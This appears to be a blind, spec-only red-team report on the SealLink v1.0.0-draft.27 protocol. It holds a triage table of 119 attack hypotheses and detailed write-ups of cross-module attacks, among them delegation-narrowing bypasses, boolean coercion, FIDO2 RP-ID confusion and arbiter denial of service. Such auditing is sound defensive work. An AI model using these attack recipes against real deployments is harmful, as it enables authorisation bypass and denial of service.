# SealLink `v1.0.0-draft.27` — Cold-Start Red-Team: Phase 1 Attack Hypotheses (spec-only, blind)

- **Target:** `relux-works/seallink-spec` tag `v1.0.0-draft.27` → commit `bff37882bcfdc0c13a3f72920d9c4699480a575b`, tree `d42d7b36c3cc271510377954d7864dadacdca163`, tag object `bfe237e62be322fdf6a524f5bbb31b9d22abd28e` (all three re-derived locally with `git rev-parse` and matched against `git ls-remote origin`).
- **Phase:** 1 of 2 — **spec-only blind threat modelling**. This file is committed as **Commit #1 before any file under `tools/` is opened**.
- **Corpus read (and only this):** `spec/SPEC-00..07`, `profiles/PROFILE-{agent,mail,artifact}-v1.md` (+ `profiles/drafts/PROFILE-{ssh,sso}-v1.md` as non-normative context), `schemas/*.schema.json`, `registry/*.json`, `conformance/schemas/*.schema.json`, `CONFORMANCE.md`, `OPEN-QUESTIONS.md`.
- **Not read in Phase 1:** `tools/`, `vectors/` (incl. `vectors/RUNNERS.md`, although it is part of the 41-file normative corpus, because the brief's Phase-1 allowlist omits it), `CHANGELOG.md`, `decisions/`, `archive/`, `guides/`, `README.md`, any `audit/*` branch, `git log/diff/show`.
- **Anchoring disclosure (honesty note):** the agent harness automatically attached a `git status` snapshot containing the *subject lines* of the 5 most recent commits (e.g. "draft.27 Wave 4: … (D27-FIX-09..10)"), and the auditor's private memory index lists one-line titles of earlier audits. Neither was used as a hypothesis source; no commit body, diff, changelog entry or earlier report was opened. Several `D27-FIX-*` / `D27-FORK-*` / `SBUG-*` labels are visible *inside the normative prose itself*; they are cited only as anchors.
- **Method:** the lead auditor read SPEC-00/01/02/03, CONFORMANCE, OPEN-QUESTIONS and the registries end-to-end, plus the cross-module seams of SPEC-04 §3/§6, SPEC-05 §2/§4/§6, SPEC-06 §2–§6, SPEC-07 §2 and PROFILE-artifact §3 (section X below). In parallel, five independent spec-only sub-reviewers — one per protocol surface (W, N, G, C, D), each bound to the same path allowlist and forbidden from opening `tools/`, `vectors/`, history or audit branches — produced the surface sections verbatim below (their spot-checked scratch helper only greps the allowlisted paths). The lead built the triage index (§0), cross-linked duplicates, and fixed the Phase-2 priority. Line anchors are `nl -ba` line numbers at `bff3788`; SPEC files use very long single-line paragraphs, so one anchor can denote a whole rule row.
- **Notation:** `<surface>-NN` (e.g. `W-01`, `X-03`). Surfaces: **W** wire/crypto/constraint/hardware-auth · **N** Namecoin consensus/scripts/custody · **G** origin & guardianship · **C** contracts/credentials/`0x14` logs · **D** grants/delegation/journal/optional modules/release gate · **X** cross-module seams (lead). Each hypothesis lists: anchors · attack · violated property · why the spec permits it · prior severity guess · Phase-2 test plan. Severity guesses are *priors*; Phase 2 decides Class I / II / III.

---

## 0. Triage index (all hypotheses) and Phase-2 test priority

`P0` = full standalone PoC with positive exploit assertion **and** negative control; `P1` = targeted reference-code test (PoC if exploitable); `P2` = spec-consistency / low-impact item, confirmed by inspection or a minimal probe. Draft-profile items (`profiles/drafts/`, explicitly **non-normative** per `SPEC-00 §5.1(2)`) are marked *draft*. Severity column = Phase-1 prior only.

| ID | Phase-2 | Prior severity | Hypothesis (short) | Dup / related |
| --- | :-: | --- | --- | --- |
| X-01 | P0 | MEDIUM | `registry/constraints.json` `prefix`/`suffix` `narrowing_rule` omits the schema-type guard that SPEC-01 §6.2 makes normative (prose ≠ registry → chil… | W-01 |
| X-02 | P1 | MEDIUM if reachable | Python `bool ⊂ int` coercion in predicate matching for untyped/opaque invocation arguments |  |
| X-03 | P1 | LOW–MEDIUM (spec tex | FIDO2 `auth-challenge`/`auth-upgrade` with `expected_rp_id` unconfigured: exact-host rule (SPEC-01) vs suffix-derivation rule (SPEC-03 §5(8)) |  |
| X-04 | P0 | MEDIUM if code skips | `min_presence` against a non-FIDO2 `sets.auth` key whose `presence` is (by canonical encoding) omitted | W-05 |
| X-05 | P1 | LOW–MEDIUM (consiste | `NAME_ROLE_CHANGED` epoch drift: mempool closure `retired_before_height = tip+1` vs confirmed closure `= h_confirm` | N-22 |
| X-06 | P0 | MEDIUM | `h_formation` cascade falls back to `chain.tip_height` — reopening the "breaching-party DoS" the cascade exists to stop | C-07 |
| X-07 | P0 | MEDIUM–HIGH if reach | `h_formation` cascade step 2 trusts an "explicitly supplied" `anchor_height` | C-07/C-09 |
| X-08 | P1 | MEDIUM | Release gate: SSH signer aliasing across key *types* other than Ed25519 (`ecdsa-sha2-nistp256` vs `sk-ecdsa-sha2-nistp256@openssh.com`) | D-10 |
| X-09 | P1 | LOW | Owner-command `session-terminate` (Core) writes `session-state` (a `bearer-sessions` journal kind) on a Core-only host |  |
| X-10 | P2 | expected Class III | (defended on paper) Guardian-approval stale-revision replay |  |
| X-11 | P2 | expected Class III | (defended on paper) Embedded-envelope authenticity |  |
| X-12 | P2 | expected Class III | Design boundaries (expected Class III / informational) |  |
| W-01 | P0 | HIGH | `registry/constraints.json` machine rules contradict the normative prose (D27-FORK-2 type guard and the "schema-typed" coercion are missing), so a ch… | X-01 |
| W-02 | P1 | HIGH | Blind-signing wrappers let third parties mint valid SealLink signatures: `ssh-ed25519` "stock ssh-keygen over the raw digest", forwarded ssh-agent, a… |  |
| W-03 | P2 | HIGH for anyone deploying t… | PROFILE-ssh `ssh/exec`: `prefix` applied to shell command strings, unspecified `authorized_keys` quoting, `principal` not bound to the target user, a… *(draft)* |  |
| W-04 | P1 | MEDIUM | Denylist predicates over identifiers with several spellings are bypassable (exact code-point `not_in` against case-insensitive or aliasing back-ends) |  |
| W-05 | P0 | MEDIUM | `min_presence` against an omitted `presence` (non-FIDO2 `AuthEntry`) has no defined rank, allowing a UV-floor bypass and wider recipient rules in chi… | X-04 |
| W-06 | P1 | MEDIUM | Point and signature encoding aliases slip past canonical de-duplication (P-256 `x ≥ p`, Ed25519 mixed-order keys, `R = O`, high-S), so one key can fi… |  |
| W-07 | P1 | MEDIUM | JCS orders keys by UTF-16 code unit, and `in`/`not_in` operands are ordered the same way; on maps with unconstrained keys this splits verifiers, perm… |  |
| W-08 | P1 | MEDIUM | `statement-head`: an older role statement this verifier never saw rolls back a newer device statement, and different endpoint spellings split the ant… |  |
| W-09 | P2 | MEDIUM | PROFILE-ssh Model B depends on `required_roles`, which core `RecipientRule` cannot express, and the staged ticket is not bound to the signed invocati… *(draft)* |  |
| W-10 | P2 | MEDIUM | PROFILE-sso Mode A2: RP-signed challenges delivered by URL allow a session swap (login CSRF), and the flow does not fit the core `expected_hosts` der… *(draft)* |  |
| W-11 | P1 | MEDIUM | SL-IDEN-003 disjointness covers only `bip340` set entries, so the same p256, ed25519, ssh-ed25519 or fido2 key can sit in both `sets.auth` and `sets.… |  |
| W-12 | P2 | MEDIUM | `magnet:` and `ipfs:` locators: P2P peer discovery is outside the SSRF rules |  |
| W-13 | P2 | LOW | The ClauseObject LF exception is decided by shape, so it collides with untyped name-value objects |  |
| W-14 | P2 | LOW | FIDO2 CBOR extension map and clientDataJSON are underspecified, so verifiers diverge |  |
| W-15 | P2 | LOW | Verifier CPU denial of service through constraint narrowing and Step 9b.3 key validation |  |
| W-16 | P2 | LOW | SL-IDEN-002 alias list misses forms that per-character ToUpper/ToLower comparison folds (U+0131 ı, U+0130 İ) |  |
| W-17 | P2 | LOW | Opaque-scheme transport endpoints accept bare private IP addresses, and network-specific NAT64 prefixes cannot be blocked |  |
| W-18 | P2 | LOW | SL-IDEN-003 dormant `{"p":H}` enumeration has gaps, so cross-role key reuse goes undetected and verdicts depend on context | SPEC-03 gap (lead L-09) |
| W-19 | P2 | LOW | Inconsistent `fido2-es256` hashing wording; signCount and backup-state checks are only "MAY" |  |
| W-20 | P2 | LOW | Dangling or contradictory references; SL-ARCH-010 calls any such disagreement a release defect |  |
| N-01 | P0 | BLOCKER if any refer | Tier-2 SPV owner-authorship forgery: `SegWitNameUpdateProof` never binds the witness to the owner policy (key, count, order, witnessScript) |  |
| N-02 | P0 | HIGH | Tier-2 cross-page fork splice: the cursor is not bound to the page's terminal header, non-terminal pages need no freshness, and the checkpoint is cal… |  |
| N-03 | P0 | HIGH | A reorg that shifts the `0x0b` inclusion height makes the compromise break a permanent `CHAIN_FRAME_INVALID` brick and revives forged pre-frame items |  |
| N-04 | P1 | MEDIUM-HIGH | "Poison-pill" name history survives authorized transfers (time bombs from a seller, registrar, or PSBT coordinator) |  |
| N-05 | P1 | MEDIUM-HIGH | One cosigner's sighash flag (0x81, 0x41, 0x00) turns the emergency rotation into a custody break and voids the `0x0b` |  |
| N-06 | P1 | MEDIUM | Undefined SLNK-output recognition for near-miss OP_RETURNs splits implementations (brick vs ignore; `0x0b` valid vs void) |  |
| N-07 | P1 | MEDIUM | Outer-envelope-first vs authorship-first ordering lets non-owners brick names on literal implementations |  |
| N-08 | P1 | HIGH impact | Successor or cold-key thief can revoke retroactively; custody-break isolation never fires for realistic theft | X-12(b) |
| N-09 | P1 | MEDIUM | Tier-2 tail omission: overclaimed completeness, `entries_seen` blind to post-`at_height` updates, and k≥2 reconciliation still open |  |
| N-10 | P1 | MEDIUM | Uncapped post-16,384 `0x0b`/custody scans (resource exhaustion), inconsistent with SPEC-04's index-capped `0x10` |  |
| N-11 | P1 | MEDIUM-LOW | ChainView ABI holes split verdicts: vacuous `sighash_bytes`, selector malleation, OP_RETURN dedup, unconstrained map keys, adapter expiry fields |  |
| N-12 | P1 | MEDIUM-LOW | A reorg that collapses Witness Profile W causality permanently invalidates batch and child grants (`CHAIN_TX_CONSTRUCTION`, non-retryable) |  |
| N-13 | P1 | MEDIUM-LOW | Trust-root override cancellation "via an owner-authored `SIGHASH_ALL` `OP_NAME_UPDATE`" has no defined trigger |  |
| N-14 | P2 | LOW-MEDIUM | Tier-2 cannot enforce Namecoin name-DB consensus, and `expected_registration` is optional, allowing fake registrations |  |
| N-15 | P2 | LOW-MEDIUM | Tier-1/Tier-2 parity gaps on custody segments and the rebind knob |  |
| N-16 | P2 | LOW-MEDIUM | The "unconditional pre-`h_seg`" custody rule is not operationalized in the name-history algorithms |  |
| N-17 | P2 | LOW-MEDIUM | Benign or wallet-induced events latch `custody_broken` permanently (and P2TR is anyone-can-spend on Namecoin) |  |
| N-18 | P2 | LOW-MEDIUM | P2A/TRUC fast revocation assumes nc28 package relay at merge-mining pools |  |
| N-19 | P2 | LOW | Refusal registry marks permanent conditions as retryable |  |
| N-20 | P2 | LOW | Retarget `epoch_start_time` is ambiguous when the checkpoint or page start sits on a retarget boundary |  |
| N-21 | P2 | LOW | A same-block custody break (`h_seg == at_height`) is not stopped (strict `>`) |  |
| N-22 | P1 | LOW | A mempool-observed owner `link.grant` change writes a permanent `NAME_ROLE_CHANGED` closure even if it never confirms | X-05 |
| G-01 | P0 | BLOCKER | A recovery opened before majority and maturing after it turns the custodians' registration into the "emancipated adult" |  |
| G-02 | P0 | HIGH | Rules applied "before loop scheduling" (overlap, 16-cap, "second T_rec while pending") disagree with the same-height phase order |  |
| G-03 | P0 | HIGH | Former guardianship institutions keep a lifetime kill switch over an emancipated adult |  |
| G-04 | P0 | HIGH | The `0x10` "PROVIDED" clause, read literally, locks adults whose majority date has been disclosed out of their own veto |  |
| G-05 | P0 | HIGH | Guardian-slot closures scoped by `observed_height` make a ward contract's historical validity depend on the verifier | C-10 |
| G-06 | P0 | HIGH | The Path-2 anti-brick exemption covers only a superseded `B_1`; hostile custodians of any other lineage can brick emancipation |  |
| G-07 | P0 | HIGH | Checks on `b2_reg` leak into the supposedly pre-`b2_reg` inertness filter (a thief with the hot key can force a fail-closed brick) |  |
| G-08 | P1 | MEDIUM-HIGH | Deposed holders of the ward's name key keep a veto over court recovery until majority (and can freeze the ward) |  |
| G-09 | P1 | MEDIUM | The window between maturity and activation has no veto, so a rogue court pair plus one censored block can seize a voluntary rebind |  |
| G-10 | P1 | MEDIUM | An incoming guardian's assent is not bound to the specific `seallink-guardian/1` record (replay across slots, wards and terms) |  |
| G-11 | P1 | MEDIUM | Keys for the childhood-`0x0c` disjointness check come from an off-chain JSON the spec says is never required |  |
| G-12 | P1 | MEDIUM | Same-block `0x10` on a recovery opened by an intercept: Phase 3 and Phase 4b disagree |  |
| G-13 | P1 | MEDIUM-LOW | A `0x13` confirmed while a `0x0c` recovery is pending is not listed as inert |  |
| G-14 | P2 | MEDIUM-LOW | `retain_vacant` carries an `initial_vacant` slot into revision 2 or later: is `0x12` still legal, and which commitment applies? |  |
| G-15 | P1 | MEDIUM | The lifetime `MAX_AUTOMATON_STEPS` budget can be burned in advance by a temporary controller (a brick recovery cannot fix) | X-12(c) |
| G-16 | P2 | LOW | The HASH160 disjointness check covers only compressed key encodings |  |
| G-17 | P2 | LOW | Some status-spine transitions are undefined (a second `capacity/1` from `emancipated`; a `capacity/1` before `h_bind`) |  |
| G-18 | P2 | LOW-MEDIUM | A guardian's `NamePin` `owner_policy` must match exactly, while issuers survive key rotation on `(name, registration)` |  |
| G-19 | P2 | LOW | Miners can manipulate timestamps or reorg at the majority and deadline boundaries |  |
| C-01 | P0 | BLOCKER | Mode 4 `cp_next_raw_hex` convicts an honest log whose in-flight checkpoint confirms after a name-state change (rotation window, `destAddress`-less re… |  |
| C-02 | P0 | HIGH | A backdated `0x0b(role="log_seal")` freeze silently un-revokes credentials, launders operator fraud, and makes the log permanently irrevocable |  |
| C-03 | P0 | HIGH | Queued pre-rotation state records: a prover-supplied `rec_b_inclusion` forces strict `h_intro` evaluation, defeating the promised `[h_a, h_b]` lenien… |  |
| C-04 | P0 | HIGH | Contract seal keys and outpoint are never bound to parties, and the on-chain `keys.arbiter` is excluded from the neutrality check, so one party can t… |  |
| C-05 | P0 | HIGH if any conforming impl… | An SMT leaf that points to an *invalid* state record: the decision table has no fail-closed rule (holder omits `state_record_inclusion` after a key r… |  |
| C-06 | P0 | HIGH impact with med | Mode 2 assumes batch items are applied to the SMT in the same checkpoint but never states that rule, never validates `revocation`, and the rule is un… |  |
| C-07 | P0 | MEDIUM | `h_formation` can be chosen by the presenter (duplicable `0x07`, silent fallback, caller `anchor_height`, seal confirmation timed by the funder), whi… | X-06/X-07 |
| C-08 | P1 | MEDIUM | Provisional gossip veto: superseded, maximum-`state_seq` or foreign-log revocations cannot be overridden (permanent artifact DoS by any relayer) |  |
| C-09 | P0 | MEDIUM | `anchor_height` and `anchor_time` are unauthenticated inputs to `verify_assent` and `verify_contract_assents` (freshness, `h_anchor`, `h_formation`) | X-07 |
| C-10 | P1 | MEDIUM | Race between a guardian halt and a `0x07` anchor: `guardian_slot` closures are scoped by the verifier's local `observed_height`, so warm and cold ver… | G-05 |
| C-11 | P1 | MEDIUM | The maturing-successor grace window plus an anyone-can-spend `P2A` lets a revoked item be admitted for a window the attacker can extend |  |
| C-12 | P1 | MEDIUM | The neutrality slice is exponential and fails closed when any former guardian's name does not resolve (DoS against arbiter and moderated contracts) |  |
| C-13 | P1 | MEDIUM | Gaps in TEA historical-item scope: a pre-TEA suffix is required but forbidden, and `anchor_target_cp` is undefined once a non-terminal TEA log hands … |  |
| C-14 | P1 | MEDIUM | One `head_inclusion_proof` / `head_consistency_proof` slot is claimed by the TEA continuity, stateful-jump and superfluous-proof rules at once (TEA a… |  |
| C-15 | P2 | LOW | `0x0b` frames take effect at depth 1 with durable closures, and the order of fraud versus freeze processing splits verifiers forever |  |
| C-16 | P2 | LOW | Freeze boundary cases: a handover-terminal frozen head versus heartbeat, a log-scoped freeze older than the scoped log, and `h_cp1 == h_seg` in the s… |  |
| C-17 | P2 | LOW | The TEA's `log_root_height` is trusted but never checked against the chain on the TEA path, yet it decides post-theft freeze scope and unconditional … |  |
| C-18 | P2 | LOW | An honest reorg forces the operator to re-sign a checkpoint (the issuer pin is inside `checkpoint_state_id`), which the journal detects as `LOG_COMPR… |  |
| C-19 | P2 | LOW | `verify_termination` is non-monotonic in confirmation depth and checks statements against live keys; the effect of a detached termination is undefined |  |
| C-20 | P2 | LOW | The `0x03` verdict anchor is not bound to a grant-seal spend, the verdict chain is checked only one hop back, and `tip_height` is unchecked |  |
| C-21 | P2 | LOW | The persisted log-head schemas disagree with the prose |  |
| D-01 | P0 | HIGH | Emergency `halt` is not fail-open: closing the grant/contract freezes a running `agent/session` in place |  |
| D-02 | P0 | HIGH | Attended "start-anew" recovery forgets settled usage and mempool-witnessed closures, so the budget can be spent twice after a restore |  |
| D-03 | P0 | MEDIUM | Overlay flush requires "local executor target" authentication, but the executor target is verified after the revocation refusals return (Steps 6–8 / … |  |
| D-04 | P1 | MEDIUM | Recovery cutoff trusts an operator-supplied `fenced_at` and any confirmed boundary block, which reopens replay of pre-crash invocations |  |
| D-05 | P1 | MEDIUM | Session extender's AuthEntry is never tracked: a revoked device keeps the bearer token it rotated in |  |
| D-06 | P1 | MEDIUM | `agent/session` operations are not bound to the grant or recipient that started the session (cross-grantee halt/checkpoint/start) |  |
| D-07 | P1 | MEDIUM | `mail/list` `snapshot_id` is not bound to grant, target, folder or requester, so paging continues after revocation or across grants |  |
| D-08 | P1 | MEDIUM | Federation never cryptographically proves that the presenter controls `grant.recipient`; `peer_ctx` is trusted |  |
| D-09 | P1 | MEDIUM | R8.5 exact DP has an exponential NO-instance search that is re-run on every invocation and bearer use (CPU DoS) |  |
| D-10 | P1 | MEDIUM | Release-gate trust root is a mutable branch; attestation `repo_commit` is only format-checked and is per-implementer | X-08 |
| D-11 | P1 | MEDIUM | Contradictory release-freeze rules: SPEC-00 allows non-normative errata between RC and final; CONFORMANCE forbids them |  |
| D-12 | P1 | MEDIUM-LOW | `predecessor_grant_seals[]` is chosen by the source, never approved by the holder, and may be empty |  |
| D-13 | P1 | MEDIUM-LOW | Migration proof (a): the `absent_from_utxo` branch skips the spend-depth requirement |  |
| D-14 | P1 | MEDIUM-LOW | Zero-debit `halt` cap: under-specified key, refund-based flooding, one-shot "kill-only" grants, and session quotas that block halts |  |
| D-15 | P1 | MEDIUM-LOW | Recovery cutoff and burn semantics contradict each other |  |
| D-16 | P1 | MEDIUM-LOW | Per-use `link.grant` re-resolution pinned to `root_recent_height` may miss post-issuance rotation (and the field is optional) |  |
| D-17 | P1 | MEDIUM-LOW | Session prose vs schema: `close` must carry `quotas`; `session-state` mandatory fields are optional; Class-2 open for Class-1 actions |  |
| D-18 | P1 | MEDIUM-LOW | SPEC-05 checks the nonexistent `parent.delegate.notary_name`, so per-group notary designation is not enforced |  |
| D-19 | P2 | LOW-MEDIUM | Settlement `bucket_id`/`grant_id` derivation is unspecified, enabling cross-bucket refunds |  |
| D-20 | P2 | LOW-MEDIUM | Ambiguous CAS outcomes: "discard on failure" self-fences, and a crash after a refused write commits it on restart |  |
| D-21 | P2 | LOW-MEDIUM | Unsigned caller-supplied `bearer_token` allows front-running token substitution and gives a token-in-use oracle |  |
| D-22 | P2 | LOW-MEDIUM | Bearer session scoping: opener-declared count ceilings can be silently ignored, and sessions cannot be narrowed by action |  |
| D-23 | P2 | LOW-MEDIUM | The migration watermark has no source `journal_id`, causing lockouts after a source reset and resets at the destination |  |
| D-24 | P2 | LOW-MEDIUM | `resource_path` confinement: `prefix` has no segment boundary, and executed path equality is lexical |  |
| D-25 | P2 | LOW | `suffix` predicates on `to`/`sender_domain` have no label boundary; `SingleAddrSpec` allows routing characters |  |

Totals: 119 hypotheses — P0 27, P1 50, P2 42.

## 0b. Lead triage: cross-surface themes worth attacking first

1. **Prose ≠ registry ≠ schema (SL-ARCH-010 "defective release" by definition):** X-01/W-01 (constraint narrowing rule), D-17 (session `close` `quotas`), D-18 (`parent.delegate.notary_name`), C-21 (log-head seeds), N-19 (retryable flags), W-20, D-11 (two different RC→final freeze allowlists).
2. **Fraud-proof kill switches that convict honest operators:** C-01 (Mode 4 raw path after a lawful rotation), C-03 (prover-chosen `rec_b_inclusion`), C-06 (Mode 2 apply-in-same-checkpoint assumption) — a single public proof writes a permanent `LOG_COMPROMISED` over a whole lineage.
3. **Identity capture / brick in the origin automaton:** G-01 (pre-majority `0x0c` maturing post-trigger emancipates custodians), G-03 (roster/slot spines keep a lifetime kill switch after State 4), G-06, G-07 (b2_reg leak into the inertness filter), G-02/G-04/G-12/G-13 (order-dependent outcomes = consensus split).
4. **Tier-2 SPV authenticity:** N-01 (witness never bound to owner policy), N-02 (cross-page fork splice), N-14 (registration uniqueness unenforceable without pin).
5. **Journal / crash-recovery amnesia:** D-02 (start-anew recovery restores stale balances), D-04 (unauthenticated `fenced_at`), D-15, D-20; plus D-01 (emergency `halt` refused after revocation).
6. **Presenter-chosen evaluation heights:** X-06/X-07/C-07/C-09 (`h_formation`, `anchor_height`, `anchor_time`), G-05/C-10 (verifier-local `observed_height`).

---

## X — Cross-module seams & lead-auditor hypotheses

### X-01 `registry/constraints.json` `prefix`/`suffix` `narrowing_rule` omits the schema-type guard that SPEC-01 §6.2 makes normative (prose ≠ registry → child-wider delegation)
- **Anchors:** `spec/SPEC-01-wire-and-crypto.md:180-185` (prefix/suffix rows + "schema-type-aware narrowing" note: `eq`/`in` children allowed "strictly when the target argument's declared schema type is `string` — NEVER on `uint53` or unknown/untyped fields"); `registry/constraints.json` → `predicates[op=prefix].narrowing_rule` and `predicates[op=suffix].narrowing_rule` (`... or (child.op == 'eq' and isinstance(child.operand, str) and child.operand.startswith(parent.operand)) or (child.op == 'in' and all(v.startswith(parent.operand) for v in child.operand))` — **no arg-type condition**); `SPEC-00:113` (`SL-ARCH-010`: prose/registry disagreement = defective release); `SPEC-06:169` Step 11d evaluates `where` only against the *leaf* grant's capabilities, so the template's `where` is enforced at depth 2 *only* through the Step-9 child-narrowing check.
- **Attack:** root issuer delegates a template capability `{action: X, where: {n: {"prefix": "1"}}}` for an action whose argument `n` is `uint53` (local extension profile) or has no declared type. The delegate signs a child with `where: {n: {"eq": "12"}}`. Template `prefix("1")` matches only JSON *strings*; child `eq("12")` also matches the JSON integer `12` (canonical-`uint64_str` coercion). A verifier that implements the machine-readable registry rule accepts the child (no `GRANT_CHILD_WIDER`), then admits invocations with `n = 12` that the root template never authorised.
- **Property:** monotonic attenuation (`SL-ARCH-005`, `SL-WIRE-017`).
- **Severity prior:** MEDIUM (narrow preconditions: custom/locally-profiled action + numeric arg + prefix/suffix template), but it is a textbook SL-ARCH-010 defect on the exact D27-FORK-2 surface.
- **Phase 2:** (a) drive the reference child-narrowing function with `uint53`, unknown-type and `string` args and both `eq`/`in` children; (b) grep how the reference consumes `registry/constraints.json` (does it execute/compile `narrowing_rule`?); (c) Class II if code defends but registry stays wrong.

### X-02 Python `bool ⊂ int` coercion in predicate matching for untyped/opaque invocation arguments
- **Anchors:** `registry/constraints.json` `match_rule`s (all explicitly add `not isinstance(arg, bool)`); `SPEC-01:173-183`; `SPEC-06:169` (11d `where` evaluated against `payload.arguments`, an opaque user-keyed map for unregistered actions).
- **Attack:** invocation for an action with no strict argument schema supplies `{"n": true}` where the grant says `{"n": {"eq": "1"}}` / `{"in": ["1"]}` / `{"range": ["1","1"]}` / `{"not_in": ["0"]}`. In Python `True == 1` and `isinstance(True, int)`; a sloppy uint53 branch admits `true` as `1`.
- **Severity prior:** MEDIUM if reachable (constraint bypass with a type-confused argument); otherwise Class III.
- **Phase 2:** call the reference predicate evaluator directly with booleans for every operator; then full `admit_and_reserve` with an extension action.

### X-03 FIDO2 `auth-challenge`/`auth-upgrade` with `expected_rp_id` unconfigured: exact-host rule (SPEC-01) vs suffix-derivation rule (SPEC-03 §5(8))
- **Anchors:** `SPEC-01:74` (without `eff_rp`, `sig_rp_id` MUST exact-match the parsed host of `service_id` → `AUTH_CHALLENGE_INVALID`); `SPEC-03:186` (expected-hosts derivation accepts `svc_h == sig_rp_id or svc_h.endswith("." + sig_rp_id)`).
- **Attack:** `service_id = "https://login.example.com"`, `rp_id = "example.com"`, origin `https://login.example.com`, verifier without `expected_rp_id`. If an implementation runs only the §5(8) derivation, an assertion scoped to the apex RP is accepted for a sub-host service (cross-subdomain credential use the spec explicitly forbids).
- **Severity prior:** LOW–MEDIUM (spec text is self-consistent only if both checks run in order).
- **Phase 2:** reference `verify_auth_challenge` with a valid `fido2-es256` assertion for that tuple; expect `AUTH_CHALLENGE_INVALID`.

### X-04 `min_presence` against a non-FIDO2 `sets.auth` key whose `presence` is (by canonical encoding) omitted
- **Anchors:** `SPEC-01:99-106` (non-FIDO2 `AuthEntry` MUST omit `presence`; total order `none(0) < declared(1) < up(2) < uv(3)`); `SPEC-06:146` (named recipient: `entry.presence >= min_presence`); `SPEC-06:113` (`exact_key` order `omitted (0) < "up" (2) < "uv" (3)`).
- **Attack:** grant `recipient: {mode:"name", min_presence:"uv"}`; the holder invokes with an enrolled `bip340`/`ssh-ed25519` auth key (no presence). An implementation that treats "absent" as "not applicable" admits an invocation with zero user-presence proof.
- **Severity prior:** MEDIUM if code skips; spec intent is clear only via the `exact_key` sentence.
- **Phase 2:** reference named-recipient invocation with `min_presence` and a non-FIDO2 auth key (module enabled). Expect `WIRE_SIGNATURE`.

### X-05 `NAME_ROLE_CHANGED` epoch drift: mempool closure `retired_before_height = tip+1` vs confirmed closure `= h_confirm`
- **Anchors:** `SPEC-03:44` (`SL-IDEN-004`), `SPEC-06 §6` closure monotonicity via `max(retired_before_height)`.
- **Attack:** owner rotates `link.grant` (mempool at tip `T`, confirms at `h' > T+1`). A grant signed under the *old* key with `recent_block ∈ [T+1, h')` is evaluated by (i) a stateful verifier that saw the mempool tx (closure epoch `T+1`) and (ii) a fresh verifier (closure epoch `h'`); verdicts may diverge, and the stateful epoch may never tighten if the later confirmed write is treated as an idempotent duplicate.
- **Severity prior:** LOW–MEDIUM (consistency/old-key window).
- **Phase 2:** two journals, same grant, compare refusal codes before/after confirmation.

### X-06 `h_formation` cascade falls back to `chain.tip_height` — reopening the "breaching-party DoS" the cascade exists to stop
- **Anchors:** `SPEC-05:70+` (4-step cascade; step 4 `min(window.not_before_height, tip)` if `> 0` else `chain.tip_height`); same paragraph: neutrality slice includes every party's `owner_policy` keys (x-only, ECDSA keys stripped to 32-byte x) and dormant `{"p": H}` pins, any overlap → `WIRE_SIGNATURE`.
- **Attack:** unanchored contract (no `0x07`, no confirmed `contract.seal`, `window.not_before_height = 0` or omitted). When the arbiter is about to terminate/rule, the breaching party performs one owner-authored name update setting its `owner_policy` to `multisig 1-of-2 [own_key, 02‖arbiter_x]` (no arbiter private key needed). At `h_formation = tip`, the slice now overlaps → arbiter termination/verdict refused `WIRE_SIGNATURE` indefinitely.
- **Severity prior:** MEDIUM (dispute-resolution DoS by a counterparty) — HIGH if `contract.seal` confirmation does not apply to the arbiter flow.
- **Phase 2:** reference `verify_termination(termination_branch="arbiter")` / `verify_verdict` with such a contract before/after the party's update.

### X-07 `h_formation` cascade step 2 trusts an "explicitly supplied" `anchor_height`
- **Anchors:** `SPEC-05` cascade step 2 (`anchor_height` "when explicitly supplied to `verify_contract_assents`"); `SPEC-05 §2.2` (anchor height/time pairing rule only checks presence of both).
- **Attack:** if any entrypoint forwards a presenter-bundle `anchor_height` without a confirmed `0x07`/`0x01`/`0x02` behind it, the presenter chooses the formation height (e.g. a height before an arbiter/party key collision, or before a guardian was activated), and also the ward-roster evaluation height `h_anchor`.
- **Severity prior:** MEDIUM–HIGH if reachable; Class III if every caller derives `anchor_height` from a verified anchor tx.
- **Phase 2:** trace every caller of the assent/termination/verdict verifiers for the provenance of `anchor_height`.

### X-08 Release gate: SSH signer aliasing across key *types* other than Ed25519 (`ecdsa-sha2-nistp256` vs `sk-ecdsa-sha2-nistp256@openssh.com`)
- **Anchors:** `CONFORMANCE.md:68` (distinct Go/Rust principals AND distinct extracted signing keys, neither in `ALLOWED_SIGNERS`), `CONFORMANCE.md:107` (cross-key-type alias ban phrased with the Ed25519 example only).
- **Attack:** one party registers the same P-256 point as `ecdsa-sha2-nistp256` (Go) and as `sk-ecdsa-sha2-nistp256@openssh.com` (Rust, any application string); blob-level comparison sees two distinct keys, so one implementer satisfies the "two independent clean-room attestations" gate alone. (OpenSSH only parses uncompressed EC points, so the compressed/uncompressed alias is *not* usable.)
- **Severity prior:** MEDIUM (supply-chain gate integrity; insider-only).
- **Phase 2:** feed the gate's signer parser/distinctness check both blobs.

### X-09 Owner-command `session-terminate` (Core) writes `session-state` (a `bearer-sessions` journal kind) on a Core-only host
- **Anchors:** `SPEC-03:202-204` (L1 `session-terminate` appends `session-state op=close` before the nonce); `SPEC-01:215` / `SPEC-06 §6(1)` (journal enforces `enabled_modules` on `session-state` → `ACTION_UNSUPPORTED`); Step 7b sub-kind list does not include `session-terminate`.
- **Attack/defect:** deterministic refusal-code divergence or a half-applied command when `bearer-sessions` is disabled (nonce not burned / burned).
- **Severity prior:** LOW.
- **Phase 2:** reference `verify_owner_command(session-terminate)` with `enabled_modules={"core"}`.

### X-10 (defended on paper) Guardian-approval stale-revision replay
- `SPEC-04 §3.3(3)` requires `payload.guardian_context.revision` to equal the *latest effective* roster revision (`GUARDIAN_QUORUM_UNMET`), and `SL-WIRE-013(5)` slot-binds each approval digest. Expected Class III; Phase 2 sanity test only.

### X-11 (defended on paper) Embedded-envelope authenticity
- Step 9b.4 verifies only top-level envelopes; embedded envelopes appear only in `LogStateRecord`, `StateRecordInclusion`, `PredecessorTerminalCheckpoint`, `LogFraudProof`, artifact tickets and runner `LogCtx` (schema scan). Phase 2: confirm each domain verifier re-verifies the embedded `LogCheckpoint`/`NotaryAct`/`ReleaseRecord` signature (or authenticates it via the `0x14` commitment) before using its roots.

### X-12 Design boundaries (expected Class III / informational)
